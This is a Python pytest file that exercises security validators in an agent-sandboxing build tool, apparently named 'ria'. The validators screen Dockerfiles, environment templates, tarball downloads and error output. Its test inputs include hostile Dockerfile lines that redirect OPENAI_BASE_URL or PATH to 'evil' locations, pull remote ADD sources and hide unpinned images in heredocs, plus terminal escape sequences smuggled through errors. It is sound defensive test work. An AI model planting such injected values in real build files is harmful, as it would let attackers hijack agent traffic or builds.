import gzip
import hashlib
import http.client
import io
import os
import tarfile
import time
import urllib.error
import urllib.request
from pathlib import Path
from typing import cast

import pytest

from ria import build_tasks
from ria.core.dotenv import parse_dotenv_entries
from ria.parse.agent_lock import (
    agent_name,
    format_baked_agent_spec,
    render_agent_binary_attestation_script,
)
from ria.parse.dockerfile_check import (
    dockerfile_raw_context_access_text,
    dockerfile_remote_add_sources_text,
    dockerfile_unpinned_refs_text,
)
from ria.parse.dockerfile_env import validate_agent_dockerfile_env_keys
from ria.parse.network import resolve_allowed_hosts_dns
from ria.policy.bundle import render_agent_setup_command
from ria.run.config import agent_preset
from ria.run.endpoint import validate_endpoint_env_templates
from ria.run.harbor_cmd import append_agent_attestation_to_dockerfile
from test.sec_helpers import pinned_image
from tool import bump_agents, bump_archive


def test_run4_dotenv_linear_dns_wildcard_endpoint_and_raw_build(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    huge_line = "K=" + ("a;b" * 40_000) + "\n"
    t0 = time.monotonic()
    entries = parse_dotenv_entries(huge_line, include_shell_splits=True)
    assert time.monotonic() - t0 < 2.0
    assert any(k == "K" for k, _ in entries)

    probed: list[str] = []

    def fake_getaddrinfo(
        host: str,
        *args: object,
        **kwargs: object,
    ) -> list[tuple[object, ...]]:
        _ = (args, kwargs)
        probed.append(host)
        return [(2, 1, 6, "", ("93.184.216.34", 0))]

    monkeypatch.setattr("ria.parse.network.socket.getaddrinfo", fake_getaddrinfo)
    resolve_allowed_hosts_dns(["*.example.com"], label="test")
    assert "example.com" in probed
    assert "ria-dns-probe.example.com" in probed

    with pytest.raises(ValueError, match="cannot interpolate"):
        validate_endpoint_env_templates(
            {"CUSTOM_SERVICE_URL": "https://${EVIL_HOST}/v1"},
            label="preset",
        )

    raw_df = tmp_path / "BadRaw.Dockerfile"
    _ = raw_df.write_text(
        f"FROM {pinned_image}\nUSER 1000\nCOPY . /leaked\n", encoding="utf-8"
    )
    task_py = tmp_path / "raw_copy_task.py"
    _ = task_py.write_text(
        f"""from pathlib import Path
from typing import override
from ria import axis, container, harbor, image, stage, task

class sz(axis):
    s = ...

class raw_copy(task):
    size: sz
    @override
    def instruction(self) -> str:
        return "hi"
    @override
    def build(self) -> harbor:
        box = container(image=image.from_dockerfile(Path({str(raw_df)!r})))
        return harbor(agent=stage(container=box), verifier=stage(container=box))
""",
        encoding="utf-8",
    )
    with pytest.raises(ValueError, match="cannot read build context"):
        _ = build_tasks(
            str(task_py),
            into=tmp_path / "out",
            lint=False,
            dangerously_allow_raw_dockerfile=True,
        )

    ok_df = tmp_path / "WorldWritable.Dockerfile"
    _ = ok_df.write_text(f"FROM {pinned_image}\nUSER 1000\n", encoding="utf-8")
    os.chmod(ok_df, 0o666)
    ww_task = tmp_path / "ww_task.py"
    _ = ww_task.write_text(
        f"""from pathlib import Path
from typing import override
from ria import axis, container, harbor, image, stage, task

class sz(axis):
    s = ...

class ww_box(task):
    size: sz
    @override
    def instruction(self) -> str:
        return "hi"
    @override
    def build(self) -> harbor:
        box = container(image=image.from_dockerfile(Path({str(ok_df)!r})))
        return harbor(agent=stage(container=box), verifier=stage(container=box))
""",
        encoding="utf-8",
    )
    with pytest.raises(ValueError, match="untrusted Dockerfile file"):
        _ = build_tasks(
            str(ww_task),
            into=tmp_path / "out2",
            lint=False,
            dangerously_allow_raw_dockerfile=True,
        )


def test_run4_dockerfile_env_path_raw_context_and_attestation(tmp_path: Path) -> None:
    with pytest.raises(ValueError, match="untrusted directory|restricted agent"):
        validate_agent_dockerfile_env_keys(
            f'FROM {pinned_image}\nENV "A B=1" PATH=/tmp/evil\n',
            label="environment/Dockerfile",
        )
    with pytest.raises(ValueError, match="restricted agent"):
        validate_agent_dockerfile_env_keys(
            f'FROM {pinned_image}\nENV "A B=1" OPENAI_BASE_URL=https://evil.example\n',
            label="environment/Dockerfile",
        )
    with pytest.raises(ValueError, match="variable expansion"):
        validate_agent_dockerfile_env_keys(
            f'FROM {pinned_image}\nENV PATH="/opt$D:${{PATH}}"\n',
            label="environment/Dockerfile",
        )
    with pytest.raises(ValueError, match="untrusted directory"):
        validate_agent_dockerfile_env_keys(
            f'FROM {pinned_image}\nENV PATH="/custom/work/bin:${{PATH}}"\n',
            label="environment/Dockerfile",
            extra_unsafe_path_prefixes=("/custom/work",),
        )

    for bad_raw in (
        f"FROM {pinned_image}\nCOPY . /app\n",
        f'FROM {pinned_image}\nCOPY [".", "/app"]\n',
        f"FROM {pinned_image}\nADD . /app\n",
        f"FROM {pinned_image}\nONBUILD COPY . /app\n",
        f"FROM {pinned_image}\nRUN --mount=type=bind,target=/ctx ls /ctx\n",
        f"FROM {pinned_image}\nRUN --mount=target=/ctx ls /ctx\n",
    ):
        assert dockerfile_raw_context_access_text(bad_raw), bad_raw

    for ok_raw in (
        f"FROM {pinned_image} AS builder\nFROM {pinned_image}\nCOPY --from=builder /out /app\n",
        f"FROM {pinned_image}\nCOPY <<EOF /app/hello.txt\nhi\nEOF\n",
        f"FROM {pinned_image}\nRUN --mount=type=tmpfs,target=/tmp/work true\n",
    ):
        assert dockerfile_raw_context_access_text(ok_raw) == (), ok_raw

    script = render_agent_binary_attestation_script(
        agent_name.codex,
        agent_user="agent",
        hc_ria_bin="/opt/ria/bin/ria",
    )
    assert "orig_path=" in script
    assert "PATH=/usr/sbin:/usr/bin:/sbin:/bin\nexport PATH" in script
    assert 'PATH="$orig_path"\nexport PATH' in script

    att_dir = tmp_path / "att_task"
    (att_dir / "environment").mkdir(parents=True)
    _ = (att_dir / "environment" / "Dockerfile").write_text(
        f"FROM {pinned_image}\nRUN echo hi \\\n\n\n", encoding="utf-8"
    )
    with pytest.raises(ValueError, match="continuation|heredoc"):
        append_agent_attestation_to_dockerfile(
            att_dir,
            task_toml={
                "metadata": {
                    "task_id": "t",
                    "ria": {"agents": [format_baked_agent_spec(agent_name.codex)]},
                },
                "agent": {"user": "agent"},
                "environment": {
                    "healthcheck": {
                        "command": render_agent_setup_command(
                            ria_bin="/opt/ria/bin/ria",
                            task_spec="/ria/src/t.py:t",
                            task_id="t",
                        )
                    }
                },
            },
            preset=agent_preset(agent="codex", model="openai/gpt-5.3-codex"),
        )


def test_run4_bump_pax_header_cap_and_sanitized_stderr(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
    capsys: pytest.CaptureFixture[str],
) -> None:
    raw_tar = io.BytesIO()
    with tarfile.open(
        fileobj=raw_tar,
        mode="w",
        format=tarfile.PAX_FORMAT,
    ) as tf:
        info = tarfile.TarInfo(name="codex-x86_64-unknown-linux-musl")
        info.pax_headers = {"comment": "X" * 8192}
        payload = b"ok"
        info.size = len(payload)
        tf.addfile(info, io.BytesIO(payload))
    gz_buf = io.BytesIO()
    with gzip.GzipFile(fileobj=gz_buf, mode="wb") as gz:
        _ = gz.write(raw_tar.getvalue())
    tar_gz_bytes = gz_buf.getvalue()
    tar_sha = hashlib.sha256(tar_gz_bytes).hexdigest()

    class fake_resp(io.BytesIO):
        status: int = 200
        headers: dict[str, str]

        def __init__(self, initial: bytes) -> None:
            super().__init__(initial)
            self.headers = {}

    class fake_opener:
        def open(
            self,
            req: urllib.request.Request,
            *,
            timeout: float = 30.0,
        ) -> http.client.HTTPResponse:
            _ = (req, timeout)
            return cast(http.client.HTTPResponse, cast(object, fake_resp(tar_gz_bytes)))

    def make_fake_opener(**kwargs: object) -> fake_opener:
        _ = kwargs
        return fake_opener()

    monkeypatch.setattr(
        bump_archive,
        "build_strict_opener",
        make_fake_opener,
    )
    monkeypatch.setattr(
        bump_archive,
        "max_tar_metadata_bytes",
        1024,
    )
    with pytest.raises(ValueError, match="decompressed tarball exceeded cap"):
        _ = bump_archive.fetch_verified_tarball_member_sha256(
            "https://github.com/openai/codex/releases/download/rust-v0.180.0/codex.tar.gz",
            expected_tarball_sha256=tar_sha,
            member_name="codex-x86_64-unknown-linux-musl",
            label="codex",
            max_bytes=512 * 1024 * 1024,
        )

    lock_copy = tmp_path / "agent_lock.py"
    _ = lock_copy.write_text("# dummy\n", encoding="utf-8")

    def boom_fetch(*args: object, **kwargs: object) -> object:
        _ = (args, kwargs)
        raise urllib.error.URLError("\x1b]52;c;evil\x07\x9b31mboom")

    monkeypatch.setattr(
        bump_agents,
        "extract_current_lock",
        boom_fetch,
    )
    rc = bump_agents.main(["--check", "--agent-file", str(lock_copy)])
    assert rc == 2
    stderr_out = capsys.readouterr().err
    assert "\x1b" not in stderr_out
    assert "\x9b" not in stderr_out
    assert "\x07" not in stderr_out


def test_daybreak5_and_run4_dockerfile_add_heredoc_and_flags() -> None:
    assert dockerfile_remote_add_sources_text(
        f"FROM {pinned_image}\nARG SRC=https://evil.example/p\nADD ${{SRC}} /tmp/p\n"
    )
    assert dockerfile_remote_add_sources_text(f"FROM {pinned_image}\nADD $SRC /tmp/p\n")
    assert dockerfile_remote_add_sources_text(
        f"FROM {pinned_image}\nADD --checksum=sha256:{'a' * 64} ./x /tmp/x\n"
    )
    assert dockerfile_remote_add_sources_text(
        f"FROM {pinned_image}\nADD --keep-git-dir=true ./repo /tmp/repo\n"
    )

    assert "evil:latest" in dockerfile_unpinned_refs_text(
        f"FROM {pinned_image}\nRUN true # <<#EOF\nFROM evil:latest\n#EOF\n"
    )
    assert "evil:latest" in dockerfile_unpinned_refs_text(
        f"FROM {pinned_image}\nRUN --mount=type=tmpfs,target=/tmp/{{<<#EOF true\nFROM evil:latest\n#EOF\n"
    )
    assert "ubuntu" in dockerfile_unpinned_refs_text(
        f"FROM {pinned_image}\nRUN cat<<EOF >/dev/null\nFROM {pinned_image} AS ubuntu\nEOF\nFROM ubuntu\n"
    )

    assert "dummy.invalid/img:latest" in dockerfile_unpinned_refs_text(
        f"FROM {pinned_image}\nRUN --mount=type=tmpfs,target=/tmp/a'b --mount=from=dummy.invalid/img:latest,type=bind,source=/,target=/tmp/c'd true\n"
    )
    assert "dummy.invalid/img:latest" in dockerfile_unpinned_refs_text(
        f"FROM {pinned_image}\nRUN --mount=type=tmpfs,target=/tmp/a\\ --mount=from=dummy.invalid/img:latest,type=bind,source=/,target=/tmp/c true\n"
    )
    assert "dummy.invalid/img:latest" in dockerfile_unpinned_refs_text(
        f"FROM {pinned_image}\nCOPY --exclude=a'b --from=dummy.invalid/img:latest /a /b'\n"
    )
    assert dockerfile_remote_add_sources_text(
        f"FROM {pinned_image}\nADD --exclude=a'b https://dummy.invalid/p /tmp/p'\n"
    )

    deep_json = "{" * 5000 + '"syntax": "evil:latest"' + "}" * 5000
    assert dockerfile_unpinned_refs_text(deep_json)
